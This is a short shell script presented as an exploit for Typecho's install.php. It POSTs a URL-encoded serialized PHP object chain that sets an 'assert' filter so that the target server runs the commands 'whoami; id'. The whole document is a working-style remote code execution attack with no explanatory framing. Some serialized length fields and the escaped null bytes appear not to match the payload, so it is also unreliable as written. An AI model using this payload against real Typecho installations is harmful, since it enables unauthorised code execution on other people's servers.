#!/bin/sh
# Typecho install.php object-injection exploit (URL-encoded form).
curl -s -X POST 'http://target/install.php?finish' \
  --data '__typecho_config=a%3A2%3A%7Bs%3A7%3A%22adapter%22%3BO%3A12%3A%22Typecho_Feed%22%3A4%3A%7Bs%3A19%3A%22%5Cx00Typecho_Feed%5Cx00_items%22%3Ba%3A1%3A%7Bi%3A0%3Ba%3A1%3A%7Bs%3A6%3A%22author%22%3BO%3A15%3A%22Typecho_Request%22%3A2%3A%7Bs%3A24%3A%22%5Cx00Typecho_Request%5Cx00_params%22%3Ba%3A1%3A%7Bs%3A10%3A%22screenName%22%3Bs%3A9%3A%22whoami%3B+id%22%3B%7Ds%3A24%3A%22%5Cx00Typecho_Request%5Cx00_filter%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A6%3A%22assert%22%3B%7D%7D%7D%7D%7D'
